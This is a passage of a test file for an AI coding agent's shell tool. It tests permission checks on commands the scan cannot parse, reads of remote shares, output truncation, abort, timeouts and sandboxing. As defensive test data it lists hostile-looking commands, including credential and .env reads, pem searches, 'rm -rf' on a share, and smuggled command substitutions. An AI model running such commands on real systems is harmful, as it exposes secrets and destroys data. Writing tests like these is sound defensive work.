            expect(requests.map((request) => request.patterns)).toEqual([[command]])
            return requests[0].always
          })
          expect(yield* saved("cd .")).toEqual(["cd ."])
          expect(yield* saved("# note")).toEqual(["# note"])
          expect(yield* saved("# note *")).toEqual([])
          expect(yield* saved("#unread note")).toEqual([])
        }),
      ),
    60_000,
  )
})

describe("tool.shell statements the scan cannot read", () => {
  type Request = Omit<PermissionV1.Request, "id" | "sessionID" | "tool">
  // A stand-in of each name that only exits non-zero: the scan reads each command as that shell, and nothing runs.
  // Windows cannot run a script without an extension, so there it is a batch file; Vector reads a shell's kind from
  // its name without the extension.
  const standIns = Effect.fn("ShellToolTest.standIns")(function* () {
    const dir = yield* tmpdirScoped()
    return yield* Effect.forEach(["bash", "zsh"], (name) =>
      Effect.promise(async () => {
        const shell = path.join(dir, process.platform === "win32" ? `${name}.cmd` : name)
        await Bun.write(shell, process.platform === "win32" ? "@exit /b 3\r\n" : "#!/bin/sh\nexit 3\n")
        await fs.chmod(shell, 0o755)
        return { label: name, shell }
      }),
    )
  })
  // Approves every prompt but the shell's, which it decides by the agent's rules, so a denied or asked shell pattern
  // stops the command.
  const decide = (requests: Request[], ruleset: PermissionV1.Ruleset, agent: string) => ({
    ...ctx,
    agent,
    ask: (req: Request) =>
      Effect.sync(() => {
        requests.push(req)
        if (req.permission !== "bash") return
        const rules = req.patterns.map((pattern) => Permission.evaluate(req.permission, pattern, ruleset))
        if (rules.some((rule) => rule.action === "deny")) throw new PermissionV1.DeniedError({ ruleset })
        if (rules.some((rule) => rule.action === "ask")) throw new Error("asked")
      }),
  })
  const record = (requests: Request[]) => ({
    ...ctx,
    ask: (req: Request) => Effect.sync(() => void requests.push(req)),
  })

  // Command substitutions bash and zsh run although the grammar keeps them as text, a command it cannot parse, and
  // redirects from a file the scan cannot place.
  const hidden = [
    "git log --stdin <<EOF\n`echo hi`\nEOF",
    "git log -1 ${HOME#`echo hi`}",
    "git log -1 ${HOME/a/`echo hi`}",
    "git log -1; [[ x =~ `echo hi` ]]",
    "git log -1 `#c` `echo hi`",
    'git log --stdin < "$HOME/x"',
    "git log --stdin < ~root/x",
    '< "$HOME/x"',
    // A backslash-newline inside the opener.
    "git log -1 $\\\n(echo hi)",
  ]
  // Syntax only zsh runs: parameter flags and glob qualifiers that evaluate text.
  const zshOnly = ["git log -1 ${(e)X}", 'git log -1 "${(e)X}"', "git log -1 *(e:true:)", "git log -1 .env(N)"]

  it.live("the read-only agents refuse what the scan cannot read, and build asks for it", () =>
    Effect.gen(function* () {
      for (const item of yield* standIns()) {
        yield* withShell(
          item,
          Effect.gen(function* () {
            const tmp = yield* tmpdirScoped({ git: true })
            yield* runIn(
              tmp,
              Effect.gen(function* () {
                const explore = (yield* Agent.Service.use((svc) => svc.get("explore")))!
                const build = (yield* Agent.Service.use((svc) => svc.get("build")))!
                for (const command of item.label === "zsh" ? [...hidden, ...zshOnly] : hidden) {
                  const requests: Request[] = []
                  const denied = yield* fail({ command }, decide(requests, explore.permission, "explore"))
                  if (!(denied instanceof PermissionV1.DeniedError))
                    throw new Error(`[${item.label}] explore ran ${JSON.stringify(command)}: ${denied.message}`)
                  requests.length = 0
                  expect((yield* fail({ command }, decide(requests, build.permission, "build"))).message).toBe("asked")
                  expect(
                    requests.some((r) => r.permission === "bash" && r.patterns.some((p) => p.startsWith(UNREAD))),
                  ).toBe(true)
                }
              }),
            )
          }),
        )
      }
    }),
  )

  // zsh writes over a file with `>!` as it does with `>|`; to bash the `!` is the file's name.
  it.live("asks edit, and for its folder, for the file zsh's >! writes", () =>
    Effect.gen(function* () {
      for (const item of yield* standIns()) {
        yield* withShell(
          item,
          Effect.gen(function* () {
            const tmp = yield* tmpdirScoped({ git: true })
            const outside = yield* tmpdirScoped()
            const file = path.join(outside, "x").replaceAll("\\", "/")
            yield* runIn(
              tmp,
              Effect.gen(function* () {
                const zsh = item.label === "zsh"
                for (const [command, written] of [
                  ["echo a >! .env", ".env"],
                  ["echo a >>! .env", ".env"],
                  ["echo a &>! .env", ".env"],
                  ["echo a >!.env", ".env"],
                  [`echo a >! ${file}`, file],
                ] as const) {
                  const requests: Request[] = []
                  yield* run({ command }, record(requests))
                  const edits = requests.filter((r) => r.permission === "edit").flatMap((r) => r.patterns)
                  expect({
                    command,
                    edits: edits.some((name) => path.resolve(tmp, name) === path.resolve(tmp, written)),
                    folder: requests.some((r) => r.permission === "external_directory"),
                  }).toEqual({ command, edits: zsh, folder: zsh && written === file })
                }
              }),
            )
          }),
        )
      }
    }),
  )

  it.live("leaves commands the scan reads in full as they were", () =>
    Effect.gen(function* () {
      for (const item of yield* standIns()) {
        yield* withShell(
          item,
          Effect.gen(function* () {
            const tmp = yield* tmpdirScoped({ git: true })
            yield* runIn(
              tmp,
              Effect.gen(function* () {
                for (const command of [
                  "git log -1 --oneline",
                  "git status",
                  "git diff",
                  "git show --stat HEAD",
                  'git log --format="%h $(echo x)"',
                  "echo `echo hi`",
                  "ls -la",
                  "grep -rn 'a`b' .",
                  "cat README.md",
                  "find . -name '*.ts'",
                  "git log --stdin <<'EOF'\n`echo hi`\nEOF",
                  "echo \\`echo hi\\`",
                  'git log --grep="fix(app): x"',
                  "git log --format='%h (%s)'",
                ]) {
                  const requests: Request[] = []
                  yield* run({ command }, record(requests))
                  expect([command, requests.flatMap((r) => r.patterns).filter((p) => p.startsWith(UNREAD))]).toEqual([
                    command,
                    [],
                  ])
                }
              }),
            )
          }),
        )
      }
    }),
  )

  it.live(
    "asks under read for an environment file a brace or zsh glob names, and for a linked file's real folder",
    () =>
      Effect.gen(function* () {
        for (const item of yield* standIns()) {
          yield* withShell(
            item,
            Effect.gen(function* () {
              const tmp = yield* tmpdirScoped({ git: true })
              const outside = yield* tmpdirScoped()
              yield* Effect.promise(async () => {
                await Bun.write(path.join(tmp, ".env"), "PLACEHOLDER=1")
                await Bun.write(path.join(outside, "secret.txt"), "placeholder")
                await fs.symlink(path.join(outside, "secret.txt"), path.join(tmp, "keylink"))
              })
              yield* runIn(
                tmp,
                Effect.gen(function* () {
                  for (const command of ["cat .e{n,}v", "cat {.env,}", "cat .e{a..z}v"]) {
                    const requests: Request[] = []
                    yield* run({ command }, record(requests))
                    expect([
                      command,
                      requests.filter((r) => r.permission === "read").flatMap((r) => r.patterns),
                    ]).toEqual([command, expect.arrayContaining([".env"])])
                  }
                  const requests: Request[] = []
                  yield* run({ command: "git log --stdin < keylink" }, record(requests))
                  expect(
                    requests
                      .find((r) => r.permission === "external_directory")
                      ?.patterns.some((p) => p.startsWith(glob(FSUtil.realpath(outside)))),
                  ).toBe(true)
                }),
              )
            }),
          )
        }
      }),
  )
})

describe("permission for statements the scan cannot read", () => {
  test("only a rule written for them allows them; a wildcard allow asks instead", () => {
    const rules = Permission.fromConfig({ bash: { "*": "ask", "*--version": "allow", "git log*": "allow" } })
    expect(Permission.evaluate("bash", UNREAD + "git log -1 --version", rules).action).toBe("ask")
    expect(Permission.evaluate("bash", "git log -1 --version", rules).action).toBe("allow")
    expect(Permission.evaluate("bash", UNREAD + "x", Permission.fromConfig({ bash: "allow" })).action).toBe("ask")
    expect(Permission.evaluate("bash", UNREAD + "x", Permission.fromConfig({ bash: { "*": "deny" } })).action).toBe(
      "deny",
    )
    expect(
      Permission.evaluate("bash", UNREAD + "x", Permission.fromConfig({ bash: { [UNREAD + "*"]: "allow" } })).action,
    ).toBe("allow")
    // An "always" approval made from a wildcard does not cover them either.
    const approved = [{ permission: "bash", pattern: "*", action: "allow" as const }]
    expect(Permission.evaluate("bash", UNREAD + "x", rules, approved).action).toBe("ask")
  })
})

describe("tool.shell abort", () => {
  it.live(
    "preserves output when aborted",
    () =>
      runIn(
        projectRoot,
        Effect.gen(function* () {
          const controller = new AbortController()
          const collected: string[] = []
          const res = yield* run(
            {
              command: `echo before && sleep 30`,
            },
            {
              ...ctx,
              abort: controller.signal,
              metadata: (input) =>
                Effect.sync(() => {
                  const output = (input.metadata as { output?: string })?.output
                  if (output && output.includes("before") && !controller.signal.aborted) {
                    collected.push(output)
                    controller.abort()
                  }
                }),
            },
          )
          expect(res.output).toContain("before")
          expect(res.output).toContain("User aborted the command")
          expect(collected.length).toBeGreaterThan(0)
        }),
      ),
    15_000,
  )

  it.live(
    "terminates command on timeout",
    () =>
      runIn(
        projectRoot,
        Effect.gen(function* () {
          const result = yield* run({
            command: `sleep 60`,
            timeout: 500,
          })
          expect(result.output).toContain("shell tool terminated command after exceeding timeout")
          expect(result.output).toContain("retry with a larger timeout value in milliseconds")
          expect(result.metadata).toMatchObject({ exit: null, timedOut: true })
        }),
      ),
    15_000,
  )

  it.live(
    "uses RuntimeFlags bashDefaultTimeoutMs when timeout is omitted",
    () =>
      runIn(
        projectRoot,
        Effect.gen(function* () {
          const tool = yield* initShell()
          expect(tool.description).toContain("Commands time out after 500ms")
          const result = yield* tool.execute(
            {
              command: `sleep 60`,
            },
            ctx,
          )
          expect(result.output).toContain("exceeding timeout 500 ms")
        }),
      ).pipe(Effect.provide(RuntimeFlags.layer({ bashDefaultTimeoutMs: 500 }))),
    15_000,
  )

  if (process.platform !== "win32") {
    it.live("captures stderr in output", () =>
      runIn(
        projectRoot,
        Effect.gen(function* () {
          const result = yield* run({
            command: `echo stdout_msg && echo stderr_msg >&2`,
          })
          expect(result.output).toContain("stdout_msg")
          expect(result.output).toContain("stderr_msg")
          expect(result.metadata.exit).toBe(0)
        }),
      ),
    )
  }

  it.live("returns non-zero exit code", () =>
    runIn(
      projectRoot,
      Effect.gen(function* () {
        const result = yield* run({
          command: `exit 42`,
        })
        expect(result.metadata.exit).toBe(42)
      }),
    ),
  )

  it.live("streams metadata updates progressively", () =>
    runIn(
      projectRoot,
      Effect.gen(function* () {
        const updates: string[] = []
        const result = yield* run(
          {
            command: `echo first && sleep 0.1 && echo second`,
          },
          {
            ...ctx,
            metadata: (input) =>
              Effect.sync(() => {
                const output = (input.metadata as { output?: string })?.output
                if (output) updates.push(output)
              }),
          },
        )
        expect(result.output).toContain("first")
        expect(result.output).toContain("second")
        expect(updates.length).toBeGreaterThan(1)
      }),
    ),
  )
})

describe("tool.shell truncation", () => {
  it.live("truncates output exceeding line limit", () =>
    runIn(
      projectRoot,
      Effect.gen(function* () {
        const lineCount = Truncate.MAX_LINES + 500
        const result = yield* run({
          command: fill("lines", lineCount),
        })
        mustTruncate(result)
        expect(result.output).toMatch(/\.\.\.output truncated\.\.\./)
        expect(result.output).toMatch(/Full output saved to:\s+\S+/)
      }),
    ),
  )

  it.live("keeps the start and the end of long output within a 30KB budget", () =>
    runIn(
      projectRoot,
      Effect.gen(function* () {
        // 12,000 numbered lines is about 64KB: past the 30KB shell budget, under the generic line cap.
        const result = yield* run({ command: fill("lines", 12_000) })
        mustTruncate(result)
        const lines = result.output.split(/\r?\n/)
        // A build prints the failing step early and the summary late, so both ends survive.
        expect(lines).toContain("1")
        expect(lines).toContain("12000")
        expect(result.output).toMatch(/\.\.\.\d+ bytes omitted\.\.\./)
        expect(Buffer.byteLength(result.output, "utf-8")).toBeLessThan(31_000 + 500)
      }),
    ),
  )

  it.live("preserves the output tail when a large pipe chunk is followed by only a newline", () =>
    runIn(
      projectRoot,
      Effect.gen(function* () {
        const result = yield* run({ command: fill("lines", 12_000) }).pipe(
          Effect.updateService(ChildProcessSpawner.ChildProcessSpawner, (real) =>
            ChildProcessSpawner.make((command) =>
              real.spawn(command).pipe(
                Effect.map((handle) =>
                  ChildProcessSpawner.makeHandle({
                    ...handle,
                    // Windows can deliver console.log's content and final newline separately.
                    all: Stream.unwrap(
                      Stream.runCollect(handle.all).pipe(
                        Effect.map((chunks) => {
                          const bytes = Buffer.concat(chunks)
                          return Stream.make(bytes.subarray(0, -1), bytes.subarray(-1))
                        }),
                      ),
                    ),
                  }),
                ),
              ),
            ),
          ),
        )
        mustTruncate(result)
        expect(result.output.split(/\r?\n/)).toContain("12000")
        expect(result.output.split(/\r?\n/)).toContain("1")
        expect(Buffer.byteLength(result.output, "utf-8")).toBeLessThan(31_500)
      }),
    ),
  )

  it.live("truncates output exceeding byte limit", () =>
    runIn(
      projectRoot,
      Effect.gen(function* () {
        const byteCount = Truncate.MAX_BYTES + 10000
        const result = yield* run({
          command: fill("bytes", byteCount),
        })
        mustTruncate(result)
        expect(result.output).toMatch(/\.\.\.output truncated\.\.\./)
        expect(result.output).toMatch(/Full output saved to:\s+\S+/)
      }),
    ),
  )

  it.live("does not truncate small output", () =>
    runIn(
      projectRoot,
      Effect.gen(function* () {
        const result = yield* run({
          command: fill("lines", 1),
        })
        expect((result.metadata as { truncated?: boolean }).truncated).toBe(false)
        expect(result.output).toContain("1")
      }),
    ),
  )

  it.live("full output is saved to file when truncated", () =>
    runIn(
      projectRoot,
      Effect.gen(function* () {
        const lineCount = Truncate.MAX_LINES + 100
        const result = yield* run({
          command: fill("lines", lineCount),
        })
        mustTruncate(result)

        const filepath = (result.metadata as { outputPath?: string }).outputPath
        expect(filepath).toBeTruthy()

        const saved = yield* (yield* FSUtil.Service).readFileString(filepath!)
        const lines = saved.trim().split(/\r?\n/)
        expect(lines.length).toBe(lineCount)
        expect(lines[0]).toBe("1")
        expect(lines[lineCount - 1]).toBe(String(lineCount))
      }),
    ),
  )
})

// Windows signs in to another computer with the person's account to look for a file there, so before a line is allowed
// nothing may look for one: neither the scan nor a program it starts.
describe("tool.shell before a line that names another computer is allowed", () => {
  // Every name that goes to the disk or to a program in the meantime, behind the function that got it.
  const noted = <A, E, R>(names: string[], self: Effect.Effect<A, E, R>) => {
    const modules = [
      ["node:fs", { ...nodeFs }],
      ["node:fs/promises", { ...fs }],
    ] as const
    const note = (by: string, args: unknown[]) =>
      names.push(...args.flat().flatMap((arg) => (typeof arg === "string" ? [`${by} ${arg}`] : [])))
    const watched = (value: unknown, by: string): unknown =>
      typeof value === "function"
        ? new Proxy(value, {
            apply: (target, self, args) => {
              note(by, args)
              return Reflect.apply(target, self, args)
            },
            get: (target, key) =>
              key === "native" ? watched(Reflect.get(target, key), key) : Reflect.get(target, key),
          })
        : value
    return Effect.acquireUseRelease(
      Effect.sync(() => {
        for (const [name, own] of modules) {
          const all = Object.fromEntries(Object.entries(own).map(([key, value]) => [key, watched(value, key)]))
          void mock.module(name, () => ({ ...all, default: all }))
        }
        return spyOn(childProcess, "spawn")
      }),
      () => self,
      (started) =>
        Effect.sync(() => {
          for (const call of started.mock.calls) note("spawn", call.slice(0, 2))
          started.mockRestore()
          for (const [name, own] of modules) void mock.module(name, () => ({ ...own, default: own }))
        }),
    )
  }
  // What the line's first question is, and what was looked for until then.
  const before = Effect.fnUntraced(function* (args: Tool.InferParameters<typeof ShellTool>) {
    const names: string[] = []
    const requests: Array<Omit<PermissionV1.Request, "id" | "sessionID" | "tool">> = []
    const look = (files: readonly string[]) => Effect.sync(() => files.forEach((file) => FSUtil.normalizePath(file)))
    const bash = yield* initShell()
    yield* noted(
      names,
      bash
        .execute(args, {
          ...capture(requests, new Error("Not allowed.")),
          assertReadable: (input) => look(input.files),
          assertWritable: (input) => look([...input.files, ...(input.git ?? []).flatMap((item) => item.paths)]),
          assertGitReadable: (input) =>
            look([input.cwd, ...(input.args ?? []).map((arg) => path.resolve(input.cwd, arg))]),
          heldRules: (permission) =>
            Effect.succeed(
              ["*", "//made-up-host/share/private/*", "//made-up-host/share/folder/*"].map((pattern) => ({
                permission,
                pattern,
                action: "ask" as const,
              })),
            ),
        })
        .pipe(Effect.exit),
    )
    return { names, asked: requests[0] }
  })

  // Lines with a web address, where `{host}` is a computer that is none.
  const ADDRESSES = {
    all: [
      "curl https://{host}/a/b",
      "curl -o out.txt https://{host}/a/b.txt",
      "wget https://{host}/a/.env",
      "git clone https://{host}/a/b.git",
      "git clone ssh://git@{host}/a/b.git",
      "git clone git@{host}:a/b.git",
      "git ls-remote https://{host}/a/b.git",
    ],
    bash: ["X=https://{host}/a/b; curl $X", "echo 'https://{host}/a' > a.md", "open https://{host}/a"],
    ps: ["Start-Process https://{host}/a", "iwr https://{host}/a/b -OutFile b.txt", "start https://{host}/a"],
    cmd: ["start https://{host}/a", 'start "" https://{host}/a/b'],
  }
  // Lines with a file on a share, which is a path outside.
  const SHARES = {
    all: [
      "cat //{host}/share/a.txt",
      "cat //{host}/share/private/.env",
      "cat //{host}/share/*.txt",
      "cat //{host}/share/*/credentials",
      "cp src/a.ts //{host}/share/folder",
      "cd //{host}/share",
      "git diff //{host}/share/a.txt src/a.ts",
    ],
    bash: [
      "ls //{host}",
      "ls -R //{host}/share/folder",
      "grep -r x //{host}/share",
      "find //{host}/share -name '*.pem'",
      "cat '\\\\{host}\\share\\a.txt'",
      "cat '\\\\?\\UNC\\{host}\\share\\a.txt'",
      "cat < //{host}/share/a.txt",
      "cat < //{host}/share/*.txt",
      "echo x > //{host}/share/a.txt",
      "echo x | tee //{host}/share/a.txt",
      "rm -rf //{host}/share/folder",
      "cd //{host}/share && cat *.txt credentials",
      "cd //{host}/share && git status",
      "X=//{host}/share; cat $X/.env",
      "bash -c 'cat //{host}/share/.env'",
      "tar czf a.tgz --directory=//{host}/share .",
      "cat link/a.txt",
      "cat link/*.txt",
      "cd link && ls",
      "cat lin*/a.txt",
    ],
    ps: [
      "Get-Content \\\\{host}\\share\\a.txt",
      "gc FileSystem::\\\\{host}\\share\\.env",
      "Copy-Item src\\a.ts \\\\{host}\\share\\folder",
      "Set-Content -Path \\\\{host}\\share\\a.txt -Value x",
      "dir \\\\{host}\\share\\*",
      "cd \\\\{host}\\share; cat a.txt",
      "cat link\\a.txt",
    ],
    cmd: [
      "type \\\\{host}\\share\\a.txt",
      "type \\\\?\\UNC\\{host}\\share\\a.txt",
      "copy src\\a.ts \\\\{host}\\share\\folder",
      "dir \\\\{host}\\share",
      "del \\\\{host}\\share\\*.txt",
      "type link\\a.txt",
    ],
  }
  // A program the scan knows nothing of may do anything with a share, and is asked about with the folder's rules.
  const PROGRAMS = {
    all: [
      "robocopy src //{host}/share/private",
      "git -C //{host}/share/private nothing",
      "x --to=//{host}/share/private",
    ],
    bash: ["//{host}/share/private/x.exe"],
    ps: ["robocopy src \\\\{host}\\share\\private /e", "Start-Process \\\\{host}\\share\\private\\x.exe"],
    cmd: ["robocopy src \\\\{host}\\share\\private /e", "start \\\\{host}\\share\\private"],
  }

  each("no file is looked for there", (item) =>
    Effect.gen(function* () {
      const kind = PS.has(item.label) ? "ps" : item.label === "cmd" ? "cmd" : "bash"
      const tmp = yield* tmpdirScoped({ git: true })
      yield* Effect.promise(async () => {
        await Bun.write(path.join(tmp, "src/a.ts"), "x")
        if (process.platform === "win32")
          await fs.symlink("\\\\made-up-host\\share\\folder", path.join(tmp, "link"), "dir")
      })
      yield* runIn(
        tmp,
        Effect.gen(function* () {
          // What is looked for on this computer is noted, by the scan and by the programs it starts.
          expect((yield* before({ command: "cat src/noted.txt" })).names.join("\n")).toContain("noted.txt")
          expect((yield* before({ command: "git diff src/noted.txt b" })).names).toContain("spawn check-ignore")
          if (process.platform !== "win32") return
          const host = (line: string) => line.replaceAll("{host}", "made-up-host")
          // What goes through the link looks there, too.
          const there = (names: readonly string[]) =>
            names.filter(
              (name) =>
                /[\\/]{2}(?:[?.][\\/]+UNC[\\/]+)?made-up-host/i.test(name) ||
                (/[\\/]link(?:[\\/]|$)/.test(name) && !/^(?:lstat|readlink)\w* .*[\\/]link$/.test(name)),
            )
          for (const command of [...ADDRESSES.all, ...ADDRESSES[kind]].map(host)) {
            const { names, asked } = yield* before({ command })
            expect({ command, names: there(names) }).toEqual({ command, names: [] })
            expect({ command, folder: asked?.permission === "external_directory" }).toEqual({ command, folder: false })
          }
          for (const command of [...SHARES.all, ...SHARES[kind], ...PROGRAMS.all, ...PROGRAMS[kind]].map(host)) {
            const { names, asked } = yield* before({ command })
            expect({ command, names: there(names) }).toEqual({ command, names: [] })
            const named = asked?.patterns.some((pattern) => pattern.includes("made-up-host"))
            expect({ command, asked: asked?.permission, named }).toEqual({
              command,
              asked: "external_directory",
              named: true,
            })
          }
          const { names, asked } = yield* before({ command: "echo ok", workdir: "//made-up-host/share" })
          expect(there(names)).toEqual([])
          expect(asked?.patterns).toEqual(["\\\\made-up-host\\share\\*"])
        }),
      )
    }),
  )
})

const bubblewrap = process.platform === "linux" && Sandbox.sandboxAvailability("linux").supported

describe.skipIf(!bubblewrap)("shell tool sandbox in a linked worktree", () => {
  // The opt-in sandbox keeps the parent repository's objects and refs read-only, so a commit in a linked worktree,
  // such as an agent's own, fails with git's read-only file system error alone unless the tool says why.
  it.live("a commit that fails there says commits must run outside the sandbox", () =>
    Effect.gen(function* () {
      const main = yield* tmpdirScoped({ git: true })
      const linked = path.join(yield* tmpdirScoped(), "linked")
      expect(Bun.spawnSync(["git", "-C", main, "worktree", "add", "-q", "-b", "vector-task", linked]).exitCode).toBe(0)
      const previous = process.env.VECTOR_SHELL_SANDBOX
      process.env.VECTOR_SHELL_SANDBOX = "1"
      const result = yield* runIn(linked, run({ command: "git commit -q --allow-empty -m change" })).pipe(
        Effect.ensuring(
          Effect.sync(() => {
            if (previous === undefined) delete process.env.VECTOR_SHELL_SANDBOX
            else process.env.VECTOR_SHELL_SANDBOX = previous
          }),
        ),
      )
      expect(result.output).toContain("Read-only file system")
      expect(result.output).toContain("Commits must run outside the sandbox")
      expect(result.metadata.exit).not.toBe(0)
    }),
  )
})
